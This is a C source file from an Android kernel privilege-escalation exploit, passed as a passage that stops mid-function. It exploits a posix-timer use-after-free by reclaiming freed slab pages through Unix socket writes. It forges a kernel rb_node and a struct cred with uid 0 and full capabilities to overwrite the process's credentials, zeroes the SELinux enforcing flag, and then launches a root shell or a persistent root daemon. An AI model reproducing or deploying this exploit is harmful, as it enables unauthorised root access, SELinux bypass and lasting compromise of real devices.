/*
 * plant.c -- order-1 页回收载体 + 伪造 rb_node / cred（stage D）
 *
 * 移植自 GhostKey app/src/main/cpp/uaf_plant.c（同 6.6.118-android15-8 KMI）。
 * 结构、时序、模式构造均按参考实现，不做“优化”。
 *
 * ###############################################################
 * #  危险：本文件会触发真实 UAF 写。--target cred 失败时可能 panic #
 * #        重启。--target comm 是零风险验证（只改自己的 comm）。     #
 * ###############################################################
 *
 *
 * 为什么载体是 AF_UNIX SOCK_STREAM + 8192 字节
 * ------------------------------------------
 * posix_timers_cache 是 order-1（8KB / 31 个 264 字节对象）。
 * SOCK_STREAM 写 8192 字节走 sock_alloc_send_pskb 的 page frag 路径，
 * 能向 buddy 要 order-1 页，正好可以顶替被释放的 slab 页。
 *
 * 本机 bench 实测（reclaim.c）：同样的载体写 8000 字节时
 *   slab 回收率 56/67 = 83.6%
 * 说明这条载体在 miro 上是可用的，不会像 xring 在 6.18 上那样
 * 卡在“用户态拿不到 order-1 页”。
 *
 *
 * 伪造模式（两种，由 plant_cred 决定）
 * ----------------------------------
 * plant_cred = 0（铺 node，用于翻 SELinux / 改字段）：
 *     align = node_off % 24
 *     for (off = align; off + 24 <= 8192; off += 24)
 *         node[0] = 0;        // rb_parent_color
 *         node[1] = 0;        // rb_right
 *         node[2] = target;   // rb_left
 *   整页按 24 字节步长平铺，不依赖具体对象索引 —— 因此不需要
 *   知道 victim 是 31 个对象里的第几个，也就不存在“某个对象碰不到”的问题。
 *
 * plant_cred = 1（铺假 cred）：
 *     在 node_off 处放一份完整的 struct cred，各字段偏移取自 BTF。
 *     cred[0] = node_kva   —— usage 非 0，防止被提前 put_cred
 *     cred[1] = 0          —— uid / gid 为 0
 *     security 指向页内一块全零区域 —— 等价 unlabeled 域
 */

#include "miro.h"

#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <dirent.h>

#ifndef WNOWAIT
#define WNOWAIT 0x01000000
#endif

/*
 * waitid() 的 si_code 取值。
 *
 * 用自己的名字而不是 CLD_*：bionic/glibc 里它们可能是枚举而不是宏，
 * 用 #ifndef 保底会在某些 NDK 版本上产生重复定义。
 * 数值取自 POSIX（1..3）。
 */
#define KH_CLD_EXITED 1	/* 正常退出 */
#define KH_CLD_KILLED 2	/* 被信号杀死 */
#define KH_CLD_DUMPED 3	/* 因产生 core 的信号死亡 */

/* arm64 的 setfsuid/setfsgid 编号，防止个别 NDK 版本没导出 */
#ifndef SYS_setfsuid
#define SYS_setfsuid 151
#endif
#ifndef SYS_setfsgid
#define SYS_setfsgid 152
#endif
#ifndef SYS_setresuid
#define SYS_setresuid 147
#endif
#ifndef SYS_setresgid
#define SYS_setresgid 149
#endif
#ifndef SYS_setgroups
#define SYS_setgroups 159
#endif

static uint64_t g_task;
static uint64_t g_cred_kva;
static int g_carrier_len = MIRO_CARRIER_LEN;
static int g_exec_sh;
static int g_hold;
static int g_spawn_rootd;
static const char *g_exec_path = "/system/bin/sh";

/*
 * 提权后要 exec 哪个程序。
 *
 * 默认 /system/bin/sh；传自己的 su 路径就直接得到 root 的 su。
 */
void plant_set_exec_path(const char *path)
{
	if (path && path[0])
		g_exec_path = path;
}
static int g_writes_per_round = 80;
static int g_write_rounds = 6;
static int g_diag;
static int g_fake_cred = 1;

/* 1 = 伪造完整 cred（可写 FULLCAP）；0 = 零写 id 槽（无 caps） */
void plant_set_fake_cred(int on)
{
	g_fake_cred = on ? 1 : 0;
}

/*
 * ------------------------------------------------------------------ 负载节流
 *
 * ###############################################################
 * #  为什么必须有这个（这是真正造成死机的原因）                    #
 * #                                                             #
 * #  每轮 UAF 会起 3 个 locker，每个每时每刻都在做 mprotect      #
 * #  （30000 x 4096 = 120MB）。单轮 3~4 秒能跑完，设备能承受。      #
 * #                                                             #
 * #  但 --attempts 24 就是连续 90 秒 3 核满载在扭 120MB mprotect.#
 * #  实测：attempts 3 能过（~10 秒），attempts 24 必死。            #
 * #  这不是累积，是持续时间——热节流 + watchdog 直接卡死。          #
 * #                                                             #
 * #  所以：每轮之间强制冷却，并且给整个命令一个总时长预算。          #
 * ###############################################################
 */
static int g_cool_ms = 800;     /* 每轮之后冷却（给系统喘息） */
static int g_budget_s = 75;     /* 单个命令的总时长预算 */
static struct timespec g_t_start;

void plant_set_cool_ms(int ms)
{
	if (ms >= 0 && ms <= 10000)
		g_cool_ms = ms;
}

void plant_set_budget_s(int s)
{
	if (s >= 5 && s <= 900)
		g_budget_s = s;
}

/* 前置声明：定义在“本 boot 账本”那一节（plant_mark_start 要用） */
static void kh_load_flush(void);

void plant_mark_start(void)
{
	static int done;

	/*
	 * 【整条命令只计一次时间】
	 *
	 * 原来这里每次都 clock_gettime 重置。后果：
	 *   khleak root 内部会调 plant_run 两次（先 selinux、再 cred），
	 *   而 cred 阶段在 enforce=1 时还会再递归调一次 plant_run(selinux)。
	 *   每次重置 → 单条命令的实际负载上限是 75s × 2~3 = 150~225 秒，
	 *   远超 watchdog 的 ~90 秒阈值。
	 *
	 * 这就是“以前会停手提醒，现在照样死机”的直接原因：
	 * 预算还在，但只在【每个阶段】内部生效，管不到整条命令。
	 *
	 * 改成只在第一次调用时取值，之后一直沿用 —— 预算恢复成
	 * “整条命令”的总时长。
	 */
	if (done)
		return;
	clock_gettime(CLOCK_MONOTONIC, &g_t_start);
	done = 1;
	/* 退出时把本次耗时累加到“本 boot 账本”（见下） */
	atexit(kh_load_flush);
}

/* 已经跑了几秒 */
static int plant_elapsed_s(void)
{
	struct timespec now;

	if (g_t_start.tv_sec == 0 && g_t_start.tv_nsec == 0)
		return 0;
	clock_gettime(CLOCK_MONOTONIC, &now);
	return (int)(now.tv_sec - g_t_start.tv_sec);
}

/* 1 = 已超预算，应停止 */
static int plant_over_budget(void)
{
	return plant_elapsed_s() >= g_budget_s;
}

/* --------------------------------------------------- 本 boot 的累计负载账本 */

/*
 * ###############################################################
 * #  为什么光有预算还不够                                          #
 * #                                                             #
 * #  预算只管“一条命令”。但连跑 3 条命令 = 3 × 75s 照样死机。    #
 * #  实测：3 核 120MB mprotect 累计超 ~90 秒就会让 watchdog 卡死。#
 * #                                                             #
 * #  所以记一个【本 boot 累计秒数】到文件里，超过上限就拒绝运行， #
 * #  并明确要求重启。重启后 boot_id 变化 → 账本自动作废。        #
 * #                                                             #
 * #  这是原提示“请重启后再试”的语义化版本：以前只在你看到         #
 * #  [budget] 时才知道已经晚了；现在是【下次启动时就拦住你】。    #
 * ###############################################################
 */
#define KH_LOAD_FILE		"/data/local/tmp/.khleak-load"
#define KH_BOOT_BUDGET_S	150

static int kh_boot_id(char *out, size_t cap)
{
	FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");

	if (!f)
		return -1;
	if (!fgets(out, (int)cap, f)) {
		fclose(f);
		return -1;
	}
	fclose(f);
	out[strcspn(out, "\r\n")] = '\0';
	return out[0] ? 0 : -1;
}

static int kh_load_read(char *bid, size_t cap, int *secs)
{
	FILE *f = fopen(KH_LOAD_FILE, "r");
	char b[64];
	int s = 0;

	*secs = 0;
	if (!f)
		return -1;
	if (fscanf(f, "%63s %d", b, &s) != 2) {
		fclose(f);
		return -1;
	}
	fclose(f);
	snprintf(bid, cap, "%s", b);
	*secs = s < 0 ? 0 : s;
	return 0;
}

static void kh_load_write(const char *bid, int secs)
{
	FILE *f = fopen(KH_LOAD_FILE, "w");

	if (!f)
		return;		/* 目录不可写就安静退化成“无账本” */
	fprintf(f, "%s %d\n", bid, secs);
	fclose(f);
}

/* 上限可用 KH_BOOT_BUDGET 覆盖（秒） */
static int kh_boot_budget_s(void)
{
	const char *e = getenv("KH_BOOT_BUDGET");
	int v = e ? atoi(e) : 0;

	return v >= 30 ? v : KH_BOOT_BUDGET_S;
}

/* 1 = 本 boot 已累计超限，应当拒绝继续 */
static int kh_boot_load_exceeded(void)
{
	char bid[64] = { 0 }, old[64] = { 0 };
	int secs = 0, lim = kh_boot_budget_s();

	if (kh_boot_id(bid, sizeof(bid)))
		return 0;
	if (kh_load_read(old, sizeof(old), &secs))
		return 0;
	if (strcmp(bid, old)) {	/* 重启过 → 账本作废 */
		kh_load_write(bid, 0);
		return 0;
	}
	LOG("[load] 本 boot 累计对内核施压 %d 秒 / 上限 %d 秒", secs, lim);
	if (secs < lim)
		return 0;

	ERR("");
	ERR("[load] ⚠ 本次开机已经反复做过高负载（累计 %d 秒），"
	    "达到上限 %d 秒。", secs, lim);
	ERR("[load]   再跑会触发 watchdog 死机 —— 这是唯一一种“必死”的用法。");
	ERR("[load]   ★ 请【重启手机】，重启后账本自动清零。");
	ERR("[load]   确实要冒险：KH_BOOT_BUDGET=9999 khleak ...");
	ERR("");
	return 1;
}

static void kh_load_flush(void)
{
	char bid[64] = { 0 }, old[64] = { 0 };
	int secs = 0, add = plant_elapsed_s();

	if (add <= 0)
		return;
	if (kh_boot_id(bid, sizeof(bid)))
		return;
	if (kh_load_read(old, sizeof(old), &secs) || strcmp(bid, old))
		secs = 0;
	kh_load_write(bid, secs + add);
}

/* 每轮结束后的冷却（含预算检查） */
static void plant_cool(void)
{
	if (g_cool_ms > 0)
		usleep((useconds_t)g_cool_ms * 1000);
}

void plant_set_writes(int per_round, int rounds)
{
	if (per_round >= 1 && per_round <= 4096)
		g_writes_per_round = per_round;
	if (rounds >= 1 && rounds <= 64)
		g_write_rounds = rounds;
}

/* 开关重负载诊断探针（rs / tk / ems / emr）。默认关。 */
void plant_set_diag(int on)
{
	g_diag = on ? 1 : 0;
}

void plant_set_exec_sh(int on)
{
	g_exec_sh = on ? 1 : 0;
}

void plant_set_hold(int on)
{
	g_hold = on ? 1 : 0;
}

void plant_set_spawn_rootd(int on)
{
	g_spawn_rootd = on ? 1 : 0;
}

/*
 * --fsuid/--fsgid（documentados para `root` pero históricamente sin
 * parsear ni reenviar: el feature existía sólo en root_shell_run）.
 *
 * Se guardan aquí y el exec post-elevación los reenvía al reentro
 * `khleak root-shell --fsuid N ...`, que es donde se aplican de verdad
 * (setfsuid/setfsgid para que DAC vea al owner del directorio objetivo).
 * -1 = no tocar (comportamiento por defecto, fsuid=0).
 */
static int g_fsuid_arg = -1;
static int g_fsgid_arg = -1;

void plant_set_fsuid(int n)
{
	g_fsuid_arg = n;
}

void plant_set_fsgid(int n)
{
	g_fsgid_arg = n;
}

/*
 * Aplica fsuid/fsgid YA (syscall directo), para las rutas de exec que no
 * re-entran por root-shell. -1 = no tocar.
 */
void plant_apply_fsuid_now(void)
{
	if (g_fsgid_arg >= 0)
		(void)syscall(SYS_setfsgid, (unsigned)g_fsgid_arg);
	if (g_fsuid_arg >= 0)
		(void)syscall(SYS_setfsuid, (unsigned)g_fsuid_arg);
}

/*
 * spawn_rootd -- 把当前 uid=0 的 cred 交给一个常驻进程。
 *
 * 【为什么必须这么做】
 *   零写只能改【本进程】的 cred。直接退出，root 就消失了
 *   （新 adb shell 永远是 2000，重开也没用）。
 *
 *   fork 出来的子进程继承同一个 cred 对象（refcount +1），
 *   execve 成 khleak rootd 后它就在 uid=0 下常驻并监听 socket，
 *   父进程退出不影响它。这就是 64560 里 rootd + su 的结构。
 */
static int spawn_rootd(void)
{
	pid_t p = fork();

	if (p < 0) {
		ERR("[rootd] fork 失败 errno=%d", errno);
		return -1;
	}
	if (p == 0) {
		int dn;
		int lg;

		/* 脱离控制终端，避免 adb 断开时被 SIGHUP 收掉 */
		(void)setsid();
		dn = open("/dev/null", O_RDWR);
		if (dn >= 0) {
			(void)dup2(dn, 0);
			if (dn > 2)
				close(dn);
		}
		/*
		 * stdout/stderr 写入 /data/local/tmp/.khrootd.log，
		 * 因为 adb 会话随时会断，不能拿它当日志管道。
		 * rootd-stop 会一并删除。
		 */
		lg = open("/data/local/tmp/.khrootd.log",
			  O_WRONLY | O_CREAT | O_TRUNC, 0600);
		if (lg >= 0) {
			(void)dup2(lg, 1);
			(void)dup2(lg, 2);
			if (lg > 2)
				close(lg);
		}
		/*
		 * 注意：这里【不能】调 plant 的任何东西，
		 * 直接 exec 本二进制并带 rootd 子命令；
		 * 新进程会重新走 main() → rootd_run()。
		 */
		execl("/proc/self/exe", "khleak", "rootd", (char *)NULL);
		_exit(127);
	}

	LOG("[rootd] 已 spawn pid=%d（uid=0 常驻）", (int)p);
	return 0;
}

/*
 * 平铺相位覆盖。
 *
 * 24 字节平铺的前提是“pattern 第 0 字节落在页偏移 0”。
 * 但 socket 的 skb->data 前面有 headroom H：
 *     pattern byte b  ->  页偏移 H + b
 * node 在页偏移 node_off，node_off % 24 = align。
 * 要命中，必须存在 b 使 H + b ≡ align (mod 24)，即 b ≡ align - H (mod 24)。
 * 而平铺只在 b ≡ align (mod 24) 处放 node。
 * => 只有 H ≡ 0 (mod 24) 时才会命中。
 *
 * H 未知，所以用 g_phase 把平铺起点左移 g_phase 字节，
 * 逐相试探。
 *
 * 【猜错是安全的】未命中时 node 读出来是 {0,0,0}：
 * tmp = rb_left = 0 -> 走 !tmp 分支：
 *     pc = 0, parent = NULL, child = 0
 *     __rb_change_child(node, 0, NULL, root) -> root->rb_node = 0
 * root 是 head+8 的有效地址，不碰 target，也不会崩。
 */
static int g_phase = -1;
static int g_sweep;

/*
 * 上一轮 UAF 的窗口是否真的打开（release_task 时节点仍在树上）。
 *
 * 【为什么必须记下来】v24 曾经把“假 cred 未生效”一律当成“窗口已打开”，
 * 而实际上最常见的情况是 del(head!=0)=0（窗口根本没开）。
 * 于是每一轮都会走到 hazard 分支、直接中止并要求重启，
 * 成功率被锁死在“第一轮就成功”的概率上（实测 30%）。
 * 见 CHANGELOG v25。
 */
static int g_win_open;
/*
 * selinux_state 里 enforcing 字节的相对偏移（0..7）。
 *
 * 我们只能写【8 字节对齐窗口内的零】，所以要让 byte N 被覆盖，
 * 窗口末字节就必须正好落在 N 上：
 *     write_addr = selinux_state + N - 7
 * 旧代码写死 -7，即假定 N = 0（enforcing 是首成员）。
 *
 * 这个假定【未经 BTF 核实】（profile 里标的是 [T]）。
 * 若 N 不是 0，写 -7 就落在 selinux_state 前面的字节上，
 * 既不改变 enforce，也不会崩——完全是静默无效。
 */
static int g_selinux_off;

void plant_set_selinux_off(int n)
{
	g_selinux_off = (n >= 0 && n < 8) ? n : 0;
}

void plant_set_phase(int p)
{
	g_phase = (p >= 0 && p < 24) ? p : -1;
}

void plant_set_sweep(int on)
{
	g_sweep = on ? 1 : 0;
}

/*
 * 载体：完全照抄 xring xr98260p_plant.c
 *
 * 与旧实现（640 个 pair、每轮全新建/关闭、8000 字节）的关键差别：
 *   1. socketpair 在【arm 事件之前】就建好，page_freed 之后只剩下 write()
 *      这一个分配动作。旧实现是在 page_freed 之后才建 640 个 socket，
 *      1280 个 fd 与内核 socket 结构的分配会先去抢那页。
 *   2. 写入 8192 字节（不是 8000）。
 *   3. SO_SNDBUF/RCVBUF = 16MB，且 O_NONBLOCK，允许连续写 80×6 次不阻塞。
 *   4. 第一轮先 pin 到 page_free 记录里的 [cpu]，之后每写一次换一颗 CPU。
 *   5. 命中后不关 socket；未命中才关。
 */
#define XR_STREAM_PAIRS 4
#define XR_STREAM_LEN   8192
#define XR_BIGBUF       (16 << 20)

static int g_stream[XR_STREAM_PAIRS][2];
static int g_nstream;

static void stream_close(void)
{
	for (int i = 0; i < g_nstream; i++) {
		if (g_stream[i][0] >= 0)
			close(g_stream[i][0]);
		if (g_stream[i][1] >= 0)
			close(g_stream[i][1]);
		g_stream[i][0] = g_stream[i][1] = -1;
	}
	g_nstream = 0;
}

static int stream_open(void)
{
	int big = XR_BIGBUF;

	stream_close();
	for (int i = 0; i < XR_STREAM_PAIRS; i++) {
		if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_stream[i]))
			break;
		(void)setsockopt(g_stream[i][0], SOL_SOCKET, SO_SNDBUF, &big,
				 sizeof(big));
		(void)setsockopt(g_stream[i][1], SOL_SOCKET, SO_RCVBUF, &big,
				 sizeof(big));
		fcntl(g_stream[i][0], F_SETFL, O_NONBLOCK);
		fcntl(g_stream[i][1], F_SETFL, O_NONBLOCK);
		g_nstream++;
	}
	return g_nstream;
}

/* ------------------------------------------------------------------ 小工具 */

static uint64_t slide_addr(uint64_t link)
{
	return link + g_slide;
}

static uint64_t object_pfn(uint64_t kva)
{
	return (((kva) & ~UINT64_C(0xfff)) - MIRO_LINEAR_BASE) >> 12;
}

/* tracing_on = 0 -> 清空 -> tracing_on = 1 */
static int trace_off_on(void)
{
	(void)tracing_set(0);
	(void)trace_clear();
	return tracing_set(1);
}

/*
 * 在文本 trace 里找 kind 事件且 pfn 匹配的行（扫所有 CPU）。
 *
 * order 不为 NULL 时还要求行里出现该子串（如 "order=1"）。
 * 这一步很重要：只看 pfn 会把 order-0 / order-2 的分配也当成命中，
 * 而我们的载体需要的是【整块 order-1 页被我们占满】。
 *
 * want_pid >= 0 时还要求该行是我们自己（或指定 pid）发出的。
 * 【为什么必须校验】pfn 相同只证明“这一页刚被分配”，不证明是
 * 【我们】分配的。实测下游 piano 机器上目标 pfn 被 RenderThread /
 * MB.GLThread 以 order-0 抢走，我们照样认领 → rb_erase 拿别人的页
 * 内容做旋转 → kernel panic（连续两次）。
 *
 * 【为什么不能按 comm 判断】comm 只能区分“谁打印了这行记录”，
 * 而我们的 socket 写发生在主进程，所以 comm 并不携带归属信息；
 * pid 才是可以直接对比的数值。
 *
 * matched 不为 NULL 时，把第一个命中的整行拷回去（便于人工核验）。
 */
static int trace_seen_order_line(const char *kind, uint64_t pfn,
				 const char *order, long want_pid,
				 char *matched, size_t matched_cap)
{
	char exact[40];
	int ncpu = cpu_count();
	int n = snprintf(exact, sizeof(exact), "pfn=0x%" PRIx64, pfn);

	if (n <= 0)
		return 0;

	for (int cpu = 0; cpu < ncpu; cpu++) {
		char path[128];
		char line[768];
		FILE *file;

		snprintf(path, sizeof(path),
			 MIRO_TRACE_ROOT "/per_cpu/cpu%d/trace", cpu);
		file = fopen(path, "r");
		if (!file)
			continue;
		while (fgets(line, sizeof(line), file)) {
			char *hit;
			char c;

			if (!strstr(line, kind))
				continue;
			if (order && !strstr(line, order))
				continue;
			if (want_pid >= 0 && trace_line_pid(line) != want_pid)
				continue;
			hit = strstr(line, exact);
			if (!hit)
				continue;
			/* 必须整词匹配：避免 pfn=0x123 命中 pfn=0x1234 */
			c = hit[n];
			if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') ||
			    (c >= 'A' && c <= 'F'))
				continue;
			if (matched && matched_cap) {
				line[strcspn(line, "\r\n")] = '\0';
				snprintf(matched, matched_cap, "%s", line);
			}
			fclose(file);
			return 1;
		}
		fclose(file);
	}
	return 0;
}

void plant_set_carrier_len(int len)
{
	if (len > 0 && len <= 16384)
		g_carrier_len = len;
}

/* ------------------------------------------------------------------ 取 victim */

/*
 * 从 raw trace 里取第 index 个 k_itimer 地址，【不删除 timer】。
 *
 * 与 leak.c 的 leak_kitimer 的区别：那边取完就 timer_delete 掉，
 * 这里必须让 timer 活着 —— 它们是即将被 exit_itimers() 释放、
 * 然后被 release_task() 二次访问的对象。
 *
 * 参考实现只扫 cpu0，因为 exec 线程被 pin 在 cpu0 且它是唯一
 * 建 timer 的线程。这里保留同样的假设，但用 pin_any_cpu() 兜底。
 */
static int collect_nth(int index, int *count, uint64_t *chosen)
{
	uint64_t site = slide_addr(MIRO_LINK_TIMER);
	uint8_t *buf;
	size_t used = 0;
	int fd, n = 0;

	*chosen = 0;
	*count = 0;

	buf = malloc(8U << 20);
	if (!buf)
		return -1;

	fd = open(MIRO_TRACE_ROOT "/per_cpu/cpu0/trace_pipe_raw",
		  O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		free(buf);
		return -1;
	}
	alarm(2);
	while (used + 4096 < (8U << 20)) {
		ssize_t got = read(fd, buf + used, (8U << 20) - used);

		if (got <= 0)
			break;
		used += (size_t)got;
	}
	alarm(0);
	close(fd);

	for (size_t i = 0; i + 32 <= used; i++) {
		uint64_t cs, ptr, req;

		memcpy(&cs, buf + i, 8);
		if (cs != site)
			continue;
		memcpy(&ptr, buf + i + 8, 8);
		memcpy(&req, buf + i + 24, 8);
		if (req != MIRO_KITIMER_BYTES)
			continue;
		if (!is_kptr(ptr))
			continue;
		/* 264 不是 2 的幂，必须用取模 */
		if ((((ptr - MIRO_LINEAR_BASE) & (MIRO_KITIMER_SLAB_SIZE - 1)) %
		     MIRO_KITIMER_BYTES) != 0)
			continue;
		if (n == index)
			*chosen = ptr;
		n++;
	}

	free(buf);
	*count = n;
	LOG("[uaf] captured=%d chosen=0x%" PRIx64 " raw=%zu", n, *chosen,
	    used);
	return (n > index && *chosen) ? 0 : -1;
}

/* ------------------------------------------------------------------ 模式构造 */

static int build_stream_pattern(unsigned char *pat, unsigned node_off,
				uint64_t base, uint64_t target, uint64_t victim,
				int plant_cred)
{
	/* 一页 slab 的字节数：既是平铺上界，也是页内 blob 的边界 */
	const unsigned slab = MIRO_KITIMER_SLAB_SIZE;

	if (plant_cred) {
		uint64_t page = MIRO_LINEAR_BASE + (base << 12);
		uint64_t node_kva = victim + MIRO_KITIMER_NODE;
		unsigned cred_off = node_off + 24;
		unsigned blob = node_off >= 0x40 ? 0 : 0x1f00;
		uint64_t *node, *cred;

		if (cred_off + MIRO_CRED_BYTES > slab || blob + 32 > slab) {
			ERR("[cred] plant 放不下 off=0x%x slab=%u", node_off, slab);
			return -1;
		}
		if (!(cred_off >= blob + 32 ||
		      blob >= cred_off + MIRO_CRED_BYTES)) {
			ERR("[cred] blob 与 cred 重叠");
			return -1;
		}

		node = (uint64_t *)(pat + node_off);
		cred = (uint64_t *)(pat + cred_off);

		/*
		 * ###############################################################
		 * #  rb_node 与 cred 必须【分开】（照抄 xring）                    #
		 * #                                                             #
		 * #  node[0]=pc / node[1]=right / node[2]=left                  #
		 * #  rb_erase 走 !right 分支（tmp=left 非 0，child=right=0）：    #
		 * #      tmp->__rb_parent_color = pc        → *(target) = node_kva+24 #
		 * #        即 task->cred = 假 cred 地址（这就是值写！）          #
		 * #      parent = __rb_parent(pc) = node_kva + 24               #
		 * #      __rb_change_child(node, tmp, parent, root)             #
		 * #        → parent->rb_left == node ❖ → 写 parent->rb_left      #
		 * #        → cred[1]（uid/gid）= target                       #
		 * #                                                             #
		 * #  cred[1] 被写脏没关系：posix_cpu_timers_exit 结尾的         #
		 * #  str xzr,[node,#0x20]（node+32 = cred+8 = uid/gid）         #
		 * #  会把它清成 0。所以 uid/gid 最终是 0。                         #
		 * #                                                             #
		 * #  cred[1] 初值必须是 node_kva，这样 parent->rb_left == node  #
		 * #  才能成立，写才会落在 rb_left。                            #
		 * ###############################################################
		 */
		node[0] = node_kva + 24;		/* parent_color → cred 起始 */
		node[1] = 0;				/* rb_right */
		node[2] = g_task + MIRO_TASK_CRED;	/* rb_left = 写入目标 */

		cred[0] = 2;		/* usage；低 2 位作为合法 rb color → parent NULL */
		cred[1] = node_kva;	/* uid/gid；供上方 parent->rb_left 判定 */
		cred[2] = 0;		/* suid/sgid */
		cred[3] = 0;		/* euid/egid */
		cred[4] = 0;		/* fsuid/fsgid */
		cred[5] = 0;		/* securebits + pad（0x28） */
		cred[6] = MIRO_FULLCAP;	/* cap_inheritable */
		cred[7] = MIRO_FULLCAP;	/* cap_permitted */
		cred[8] = MIRO_FULLCAP;	/* cap_effective */
		cred[9] = MIRO_FULLCAP;	/* cap_bset */
		cred[10] = MIRO_FULLCAP;	/* cap_ambient */

		/* cred[16] = security（0x80），指向页内全零 blob（SID 0） */
		cred[16] = page + blob;
		cred[17] = slide_addr(MIRO_LINK_ROOT_USER);	/* 0x88 */
		cred[18] = slide_addr(MIRO_LINK_USER_NS);	/* 0x90 */
		cred[19] = slide_addr(MIRO_LINK_UCOUNTS);	/* 0x98 */
		/*
		 * groups 必须指向真实的 init_groups：
		 * prepare_creds() 里的 get_group_info(new->group_info)
		 * 【不做 NULL 检查】，NULL 会直接空指针解引用。
		 */
		cred[20] = slide_addr(MIRO_LINK_GROUPS);	/* 0xA0 */

		LOG("[cred] node=0x%" PRIx64 " cred=0x%" PRIx64
		    " task+cred=0x%" PRIx64 " off=0x%x caps=0x%" PRIx64,
		    node_kva, node_kva + 24, g_task + MIRO_TASK_CRED,
		    node_off, (uint64_t)MIRO_FULLCAP);
	} else {
		unsigned align = (g_phase >= 0) ? (unsigned)g_phase
						: (node_off % 24u);
		int tiled = 0;

		for (unsigned off = align; off + 24 <= slab; off += 24) {
			uint64_t *node = (uint64_t *)(pat + off);

			node[0] = 0;
			node[1] = 0;
			node[2] = target;
			tiled++;
		}
		LOG("[stream] tile align=%u (phase=%d) tiles=%d off=0x%x "
		    "target=0x%" PRIx64,
		    align, g_phase, tiled, node_off, target);
	}
	return 0;
}

/* ------------------------------------------------------------------ 载体 */

/*
 * 开 burst 载体并每个写一次。
 *
 * 【必须先把上一轮清掉】
 * 早期版本直接写 g_car[i] 而不 close 旧 fd，且 g_ncar 只增不减：
 * 上一轮 HIT 保留了 640 个 carrier，下一轮从 i=0 覆盖它们，
 * 导致 1280 个 fd 泄漏； g_ncar 继续涨到 1280，
 * close_carriers() 就去遍历从未初始化的槽位（野 fd / 越界）。
 * 实测多轮累积后直接重启，这是那次重启的直接原因。
 */
/* 对外：释放当前持有的载体页（失败路径必须调） */
void reclaim_release(void)
{
	stream_close();
}

/*
 * 抢页 + 铺模式。
 *
 * 步骤：
 *   1. 由 victim 算出 node 所在页的 pfn，取 & ~1 得到 order-1 base
 *   2. 构造 8KB 伪造内容
 *   3. 等 trace 里出现 mm_page_free 且 pfn == base（页真的回到了 buddy）
 *   4. 反复 write(socket, pat, len)，直到 trace 里出现
 *      mm_page_alloc 且 pfn == base（我们抢到了那一页）
 *
 * 判据用 trace 而不是猜时序，这是参考实现最关键的一点：
 * 只有 pfn 对上才算命中，否则宁可重试。
 */
/*
 * 在放行 execve 之前就 arm 事件 + 清缓冲。
 *
 * 为什么：exec 线程一放行就立即 execve，exit_itimers() 几乎同时释放 timer。
 * 若等到 reclaim_stream 里再 trace_off_on()，mm_page_free 记录已经被清掉，
 * 于是 page_freed 永远为 0，后续爆发无法判断时机（实测 3/4 轮为 0）。
 */
int reclaim_arm(void)
{
	int rc1, rc2;

	(void)buffer_set_kb(8192);
	rc1 = ev_arm("kmem", "mm_page_alloc");
	rc2 = ev_arm("kmem", "mm_page_free");
	if (rc1 || rc2)
		LOG("[stream] ev_arm alloc=%d free=%d（非 0 就看不到对应事件）",
		    rc1, rc2);
	return trace_off_on();
}

static int reclaim_stream(uint64_t victim, uint64_t target, int plant_cred);

/*
 * 从 trace 行 "<comm>-<pid> [<cpu>] ..." 取 CPU 号；失败返回 -1。
 *
 * 用途：抢页要 pin 到 page_free 发生的那颗核。
 * order-1 页回到的是【当前 CPU】的 pcplist，在别的核上写只是浪费次数
 * （下游 piano 实测：8 核盲轮转明显不如先绑 free 核）。
 */
static int line_cpu(const char *line)
{
	const char *br = strchr(line, '[');
	char *end;
	long v;

	if (!br)
		return -1;
	v = strtol(br + 1, &end, 10);
	if (end == br + 1 || v < 0 || v > 1024)
		return -1;
	return (int)v;
}

/*
 * 解析 trace 行里的 order=N；没有这字段就返回 -1。
 *
 * 【为什么不能写成 strstr(line, "order=0 ")】
 * 那依赖 order=0 后面一定跟一个空格。行尾、格式微调、
 * “order=0”后面直接接换行，都会漏判 —— 漏判 = 把 4KB 子分配
 * 当成载体页放行，而这恰好是会让 rb_erase 读垃圾的那一步。
 * 数字解析不会因格式变化而默默失效。
 */
static int line_order(const char *line)
{
	const char *p = strstr(line, "order=");
	char *end;
	long v;

	if (!p)
		return -1;
	v = strtol(p + 6, &end, 10);
	if (end == p + 6 || v < 0 || v > 16)
		return -1;
	return (int)v;
}

static int reclaim_stream(uint64_t victim, uint64_t target, int plant_cred)
{
	uint64_t node_pfn = object_pfn(victim + MIRO_KITIMER_NODE);
	uint64_t base = node_pfn & ~UINT64_C(1);
	/*
	 * slab 内偏移的掩码必须从 profile 算。写死 0x1fff 是 page_size=4096
	 * 且 order=1 的特例；换成别的 order 或 16K 页后，掩码会比 slab 还大，
	 * 算出来的 node_off 看起来“仍然合法”，实际指向另一个对象的中间。
	 */
	unsigned node_off = (unsigned)((victim + MIRO_KITIMER_NODE) &
				       (uint64_t)(MIRO_KITIMER_SLAB_SIZE - 1));
	unsigned char *pat;
	long me = (long)getpid();
	int free_cpu = -1;
	int ncpu, hit = 0, writes = 0;
	char hitline[512] = { 0 };
	char freeline[512] = { 0 };
	struct timespec start, now;

	if (node_off + 24 > MIRO_KITIMER_SLAB_SIZE) {
		ERR("[stream] node 越界 off=0x%x slab=%u", node_off,
		    MIRO_KITIMER_SLAB_SIZE);
		return -1;
	}

	pat = mmap(NULL, MIRO_KITIMER_SLAB_SIZE, PROT_READ | PROT_WRITE,
		   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (pat == MAP_FAILED)
		return -1;
	memset(pat, 0, MIRO_KITIMER_SLAB_SIZE);

	if (build_stream_pattern(pat, node_off, base, target, victim,
				 plant_cred)) {
		munmap(pat, MIRO_KITIMER_SLAB_SIZE);
		return -1;
	}

	/*
	 * 【顺序照抄 xring】先建 socket，再 arm 事件。
	 *
	 * 这样 page_freed 之后我们只需要 write()，不需要再分配任何
	 * 内核对象（socket 结构、fd、收发缓冲）。旧实现把建 socket
	 * 放在 page_freed 之后，那些分配会先于 write 去抢目标页。
	 */
	if (!stream_open()) {
		ERR("[stream] socketpair 失败");
		munmap(pat, MIRO_KITIMER_SLAB_SIZE);
		return -1;
	}

	ncpu = cpu_count();
	/*
